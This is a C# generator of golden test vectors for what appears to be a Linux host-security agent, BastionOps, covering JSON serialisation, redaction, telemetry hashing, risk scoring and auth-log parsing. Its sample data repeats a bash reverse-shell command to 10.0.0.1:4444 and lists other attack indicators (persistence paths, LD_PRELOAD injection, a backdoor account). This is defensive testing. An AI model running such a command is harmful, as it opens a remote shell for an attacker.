using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Reflection;
using System.Text.Json;
using BastionOps.Linux;
using CapabilityDenialSystem;

// GoldenVectors <output.json>
// Reference outputs of the C# implementation for the Rust parity tests.

internal static class GoldenVectors
{
    private static readonly JsonSerializerOptions StoreOptions = new() { PropertyNamingPolicy = null, WriteIndented = false };

    private static int Main(string[] args)
    {
        Environment.SetEnvironmentVariable("BASTIONOPS_NO_SYSTEM_CHANGES", "1");
        string output = args.Length > 0 ? args[0] : "golden.json";

        var root = new Dictionary<string, object>
        {
            ["generator"] = "tools/GoldenVectors (C# reference, .NET " + Environment.Version + ")",
            ["strings"] = Strings(),
            ["doubles"] = Doubles(),
            ["datetimes"] = DateTimes(),
            ["fixed2"] = Fixed2(),
            ["clean"] = CleanVectors(),
            ["redact"] = RedactVectors(),
            ["events"] = Events(),
            ["incidents"] = Incidents(),
            ["risk"] = RiskScenarios(),
            ["ruleset"] = Rulesets(),
            ["auth"] = AuthLines()
        };

        Directory.CreateDirectory(Path.GetDirectoryName(Path.GetFullPath(output)));
        File.WriteAllText(output, JsonSerializer.Serialize(root, new JsonSerializerOptions { WriteIndented = true }));
        Console.WriteLine($"wrote {output}");
        return 0;
    }

    // ---------- primitives ----------

    private static List<object> Strings()
    {
        var inputs = new List<string>();
        for (int c = 0; c < 128; c++)
            inputs.Add(((char)c).ToString());
        inputs.AddRange(new[]
        {
            "", "plain ascii", "Persistence location modified: /etc/ld.so.preload",
            "comillas \"dobles\" y 'simples'", "back\\slash", "a<b>c&d+e`f",
            "tab\there", "línea con ñ, á, é, ü, ¿?, ¡!", "€ ™ © ®", "中文", "emoji 🔥🛡️",
            new string(new[] { (char)0x80, (char)0x85, (char)0x9F, (char)0xA0 }), new string(new[] { (char)0x2028, (char)0x2029 }), ((char)0xFFFD).ToString(), "cmd=bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
        });
        return inputs.Select(s => (object)new { input = s, json = JsonSerializer.Serialize(s, StoreOptions) }).ToList();
    }

    private static List<object> Doubles()
    {
        double[] values =
        {
            0, 1, -1, 2.5, 6, 6.5, 10, 10.25, 0.1, 0.33, 0.5, 0.75, 1.25, 2.47, 99.99, 100, 0.08,
            1.0 / 3.0, 2.0 / 3.0, 0.1 + 0.2, 7.199999999999999, 12.345678, 0.0001, 0.00012, 0.00001,
            1.5e-7, 123456789012345.0, 1e14, 1e15, 1e16, 1.2345678901234567e17, -2.5, 3.5e-5, 4.9406564584124654E-324,
            double.MaxValue, 0.6, 0.6000000000000001
        };
        return values.Select(v => (object)new
        {
            bits = BitConverter.DoubleToInt64Bits(v).ToString(CultureInfo.InvariantCulture),
            json = JsonSerializer.Serialize(v, StoreOptions)
        }).ToList();
    }

    private static List<object> DateTimes()
    {
        long[] ticks =
        {
            new DateTime(2026, 11, 13, 12, 0, 0, DateTimeKind.Utc).Ticks,
            new DateTime(2026, 11, 13, 12, 0, 0, DateTimeKind.Utc).Ticks + 1,
            new DateTime(2026, 11, 13, 12, 0, 0, DateTimeKind.Utc).Ticks + 1_000_000,
            new DateTime(2026, 11, 13, 12, 0, 0, DateTimeKind.Utc).Ticks + 1_234_567,
            new DateTime(2026, 11, 13, 12, 0, 0, DateTimeKind.Utc).Ticks + 1_230_000,
            new DateTime(2000, 2, 29, 23, 59, 59, 999, DateTimeKind.Utc).Ticks,
            new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc).Ticks,
            new DateTime(9999, 12, 31, 23, 59, 59, DateTimeKind.Utc).Ticks
        };
        return ticks.Select(t =>
        {
            var dt = new DateTime(t, DateTimeKind.Utc);
            return (object)new
            {
                ticks = t.ToString(CultureInfo.InvariantCulture),
                json = JsonSerializer.Serialize(dt, StoreOptions),
                o = dt.ToString("O", CultureInfo.InvariantCulture),
                yyyymmdd = dt.ToString("yyyyMMdd", CultureInfo.InvariantCulture)
            };
        }).ToList();
    }

    private static List<object> Fixed2()
    {
        double[] values = { 0, 0.125, 0.135, 0.5, 0.505, 1.005, 2.675, 6.25, 9.995, 10, 0.4999, 0.0049, 0.005, 12.3456 };
        return values.Select(v => (object)new
        {
            bits = BitConverter.DoubleToInt64Bits(v).ToString(CultureInfo.InvariantCulture),
            text = v.ToString("0.00", CultureInfo.InvariantCulture)
        }).ToList();
    }

    private static List<object> CleanVectors()
    {
        MethodInfo clean = typeof(TelemetryStore).GetMethod("Clean", BindingFlags.NonPublic | BindingFlags.Static);
        var cases = new (string Value, int Max)[]
        {
            (null, 10), ("", 10), ("   ", 10), ("abc", 10), ("a\tb\nc\rd\u0000e\u007Ff\u0085g", 100),
            ("abcdefghij", 4), ("ñandú áéíóú", 5), ("x\u009Fy", 10), (" leading", 4)
        };
        return cases.Select(c => (object)new
        {
            input = c.Value,
            max = c.Max,
            output = (string)clean.Invoke(null, new object[] { c.Value, c.Max })
        }).ToList();
    }

    private static List<object> RedactVectors()
    {
        string[] inputs =
        {
            "", "ls -la", "mysql -u root --password=hunter2 -h db", "curl -H token=abc123 https://x",
            "app --api_key=K1 --secret=S2 --other", "PASSWORD=x TOKEN=y", "cookie=a=b=c rest",
            "passwd", "token =value", "x --ApiKey=Z"
        };
        return inputs.Select(s => (object)new { input = s, output = ProcessCommandLineRedactor.Redact(s) }).ToList();
    }

    // ---------- telemetry ----------

    private static List<object> Events()
    {
        MethodInfo hash = typeof(TelemetryStore).GetMethod("ComputeEventHash", BindingFlags.NonPublic | BindingFlags.Static);
        var start = new DateTime(2026, 11, 13, 12, 0, 0, DateTimeKind.Utc);
        var samples = new List<TelemetryEvent>
        {
            new()
            {
                sequence = 1, chain_id = "0123456789abcdef0123456789abcdef", previous_event_hash = string.Empty,
                timestamp_utc = start.AddTicks(1_234_567), event_id = "aaaabbbbccccddddeeeeffff00001111",
                event_type = "LOG", incident_id = string.Empty, severity = "THREAT", source = "ProcessMonitor",
                message = "Suspicious process pid=42 uid=0 exe=/tmp/x tags=REVERSE_SHELL :: command and control: 'bash -i' :: cmd=bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
                risk_score = 7.2, risk_confidence = 0.45, risk_verdict = "SUSPICIOUS",
                risk_tactics = new[] { "COMMAND_CONTROL", "EXECUTION" },
                risk_factors = new[] { "tactic-diversity:2", "execution-plus-command-control", "current-signal:COMMAND_CONTROL" }
            },
            new()
            {
                sequence = 2, chain_id = "0123456789abcdef0123456789abcdef", previous_event_hash = "ABCDEF",
                timestamp_utc = start.AddSeconds(5), event_id = "22223333444455556666777788889999",
                event_type = "PROCESS_START", severity = "WARNING", source = "ProcessTelemetry",
                message = "Process start pid=7 parent_pid=1", process_id = 7, parent_process_id = 1, session_id = 1000,
                process_name = "sh", parent_process_name = "nginx", image_path = "/usr/bin/dash",
                command_line = "sh -c \"id; whoami\"\twith tab", behavior_tags = new[] { "WEB_SERVER_SHELL" }
            },
            new()
            {
                sequence = 3, chain_id = "c", previous_event_hash = "PREV", timestamp_utc = start,
                event_id = "e", severity = "INFO", source = "Agent", message = "Configuración cargada: ñandú «ok» 🔥 <tag> & 'q' + `b`",
                risk_score = 0, risk_confidence = 0, risk_verdict = "NORMAL"
            },
            new() // defaults only (nulls, empty arrays)
        };

        return samples.Select(e => (object)new
        {
            line = JsonSerializer.Serialize(e, StoreOptions),
            hash = (string)hash.Invoke(null, new object[] { e })
        }).ToList();
    }

    private static List<object> Incidents()
    {
        var start = new DateTime(2026, 11, 13, 12, 0, 0, DateTimeKind.Utc);
        var items = new[]
        {
            new IncidentRecord
            {
                incident_id = "inc-0123456789abcdef0123456789abcdef", first_seen_utc = start, last_seen_utc = start.AddMinutes(3),
                max_score = 12.5, max_confidence = 0.65, event_count = 4,
                tactics = new[] { "COMMAND_CONTROL", "PERSISTENCE" }, factors = new[] { "tactic-diversity:2" },
                last_source = "AuthMonitor", last_message = "SSH brute force: 10 failed logins from 203.0.113.9 in 10 minutes (credential access)"
            },
            new IncidentRecord()
        };
        return items.Select(i => (object)new { line = JsonSerializer.Serialize(i, StoreOptions), display = i.ToDisplayString() }).ToList();
    }

    // ---------- behavior ----------

    private static List<object> RiskScenarios()
    {
        var start = new DateTime(2026, 11, 13, 12, 0, 0, DateTimeKind.Utc);
        var scenarios = new List<object>();

        void Scenario(string name, (double Seconds, string Severity, string Source, string Message)[] steps, Action<BehavioralRiskEngine> prepare = null)
        {
            var engine = new BehavioralRiskEngine();
            prepare?.Invoke(engine);
            var incidents = new IncidentManager();
            var outputs = new List<object>();
            foreach ((double seconds, string severity, string source, string message) in steps)
            {
                var observation = new SecurityObservation(start.AddSeconds(seconds), severity, source, message);
                RiskAssessment a = engine.Observe(observation);
                IncidentRecord incident = incidents.Observe(observation, a);
                outputs.Add(new
                {
                    seconds, severity, source, message,
                    score = a.Score, confidence = a.Confidence, adaptive_score = a.AdaptiveScore, verdict = a.Verdict,
                    is_duplicate = a.IsDuplicate, should_alert = a.ShouldAlert,
                    tactics = a.Tactics.ToArray(), factors = a.Factors.ToArray(),
                    compact = a.ToCompactString(),
                    incident = incident is null ? null : new
                    {
                        incident.status, incident.max_score, incident.max_confidence, incident.event_count,
                        incident.tactics, incident.factors, incident.last_source, incident.last_message,
                        first_seen_ticks = incident.first_seen_utc.Ticks.ToString(CultureInfo.InvariantCulture),
                        last_seen_ticks = incident.last_seen_utc.Ticks.ToString(CultureInfo.InvariantCulture)
                    }
                });
            }
            scenarios.Add(new { name, steps = outputs });
        }

        Scenario("lifecycle-and-info", new[]
        {
            (0.0, "AUDIT", "Agent", "BastionOps Linux agent 2.3.0 starting (pid 1)."),
            (1.0, "INFO", "Agent", "Persistence baseline created with 120 files."),
            (2.0, "AUDIT", "Isolation", "ISOLATION_ACTIVATED expires_utc=2026-11-13T14:00:00Z by=root")
        });

        Scenario("reverse-shell-chain", new[]
        {
            (0.0, "THREAT", "ProcessMonitor", "Suspicious process pid=42 uid=33 exe=/tmp/x parent=nginx(10) tags=USER_WRITABLE_PATH,REVERSE_SHELL :: executed from a world-writable path (user_writable_path); command and control: '/dev/tcp/' :: cmd=bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
            (3.0, "THREAT", "NetworkMonitor", "Connection to typical reverse-shell/C2 port: 10.0.0.5:51000 -> 10.0.0.1:4444 (tcp) (command and control)"),
            (8.0, "THREAT", "NetworkMonitor", "Connection to typical reverse-shell/C2 port: 10.0.0.5:51000 -> 10.0.0.1:4444 (tcp) (command and control)"),
            (40.0, "THREAT", "PersistenceMonitor", "Persistence location created: /etc/cron.d/x (persistence)"),
            (90.0, "THREAT", "AuthMonitor", "SSH brute force: 12 failed logins from 203.0.113.9 in 10 minutes (credential access)"),
            (400.0, "WARNING", "KernelMonitor", "Kernel module loaded: evil (verify it is expected; rootkits load as modules)")
        });

        Scenario("decay-and-window", new[]
        {
            (0.0, "WARNING", "ProcessMonitor", "Suspicious process exe=/dev/shm/a tags=USER_WRITABLE_PATH :: executed from a world-writable path (user_writable_path)"),
            (120.0, "WARNING", "ProcessMonitor", "Suspicious process exe=/dev/shm/b tags=USER_WRITABLE_PATH :: executed from a world-writable path (user_writable_path)"),
            (299.0, "ERROR", "Agent", "Sensor linux-auth failed: boom (sensor degradation)"),
            (900.0, "WARNING", "ProcessMonitor", "Suspicious process exe=/dev/shm/c tags=USER_WRITABLE_PATH :: executed from a world-writable path (user_writable_path)")
        });

        Scenario("credential-persistence-multi-source", new[]
        {
            (0.0, "THREAT", "PersistenceMonitor", "Persistence location modified: /root/.ssh/authorized_keys (SSH key persistence)"),
            (10.0, "THREAT", "AuthMonitor", "SSH brute force: 10 failed logins from 198.51.100.7 in 10 minutes (credential access)"),
            (20.0, "WARNING", "NetworkMonitor", "New listening socket: tcp/0.0.0.0:31337 (possible backdoor or unauthorized service)"),
            (25.0, "THREAT", "ProcessMonitor", "Suspicious process tags=LD_PRELOAD :: LD_PRELOAD=/tmp/x.so (library injection, defense evasion) :: cmd=sshd"),
            (30.0, "WARNING", "PersistenceMonitor", "Persistence location modified: /etc/passwd (account or privilege change, privilege escalation)")
        });

        Scenario("adaptive-memory-bonus", new[]
        {
            (0.0, "THREAT", "ProcessMonitor", "Suspicious process tags=CRYPTO_MINER :: impact: 'xmrig' :: encoded payload, c2 beacon"),
            (5.0, "THREAT", "NetworkMonitor", "outbound connection to c2 beacon")
        }, engine =>
        {
            var obs = new SecurityObservation(start, "THREAT", "Seed", "c2 beacon encoded");
            RiskAssessment seed = engine.Observe(obs);
            for (int i = 0; i < 6; i++)
                engine.LearnFromFeedback(obs, seed, malicious: true, feedbackId: "fb-" + i);
            engine.Reset();
        });

        return scenarios;
    }

    // ---------- linux auth log patterns ----------

    private static List<object> AuthLines()
    {
        System.Text.RegularExpressions.Regex Field(string name) =>
            (System.Text.RegularExpressions.Regex)typeof(AuthMonitor).GetField(name, BindingFlags.NonPublic | BindingFlags.Static).GetValue(null);
        var failed = Field("FailedLogin");
        var root = Field("AcceptedRoot");
        var account = Field("NewAccount");
        string[] lines =
        {
            "Nov 13 12:00:01 host sshd[123]: Failed password for root from 203.0.113.9 port 51234 ssh2",
            "Nov 13 12:00:02 host sshd[124]: Failed password for invalid user admin from 198.51.100.7 port 4000 ssh2",
            "Nov 13 12:00:03 host sshd[125]: Invalid user oracle from 2001:db8::5 port 22",
            "Nov 13 12:00:04 host sshd[126]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=192.0.2.44  user=root",
            "Nov 13 12:00:05 host sshd[127]: Accepted publickey for root from 10.0.0.2 port 5555 ssh2: RSA SHA256:abc",
            "Nov 13 12:00:06 host sshd[128]: Accepted password for alice from 10.0.0.3 port 5555 ssh2",
            "Nov 13 12:00:07 host useradd[900]: new user: name=backdoor, UID=1001, GID=1001, home=/home/backdoor",
            "Nov 13 12:00:08 host usermod[901]: add 'eve' to group 'sudo'",
            "Nov 13 12:00:09 host usermod[902]: change user 'eve' shell",
            "Failed password for x from nowhere port 1",
            "Failed password for fromage from 1.2.3.4 port 22",
            "Failed password from",
            "Accepted keyboard-interactive/pam for root from fe80::1 port 9 ssh2",
            "Accepted  for root from 1.1.1.1",
            "sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/ls",
            "x"
        };
        return lines.Select(line =>
        {
            var f = failed.Match(line);
            var r = root.Match(line);
            return (object)new
            {
                line,
                failed_ip = f.Success ? f.Groups["ip"].Value : null,
                root_ip = r.Success ? r.Groups["ip"].Value : null,
                account = account.IsMatch(line)
            };
        }).ToList();
    }

    // ---------- linux isolation ----------

    private static List<object> Rulesets()
    {
        string[][] cases =
        {
            Array.Empty<string>(),
            new[] { "10.0.0.5" },
            new[] { "10.0.0.5", "192.168.1.10", "2001:db8::1" },
            new[] { "not-an-ip", " 172.16.0.1 ", "", "::1" }
        };
        return cases.Select(c => (object)new
        {
            allow = c,
            ruleset = LinuxIsolation.BuildRuleset(c, out List<string> rejected),
            rejected
        }).ToList();
    }
}
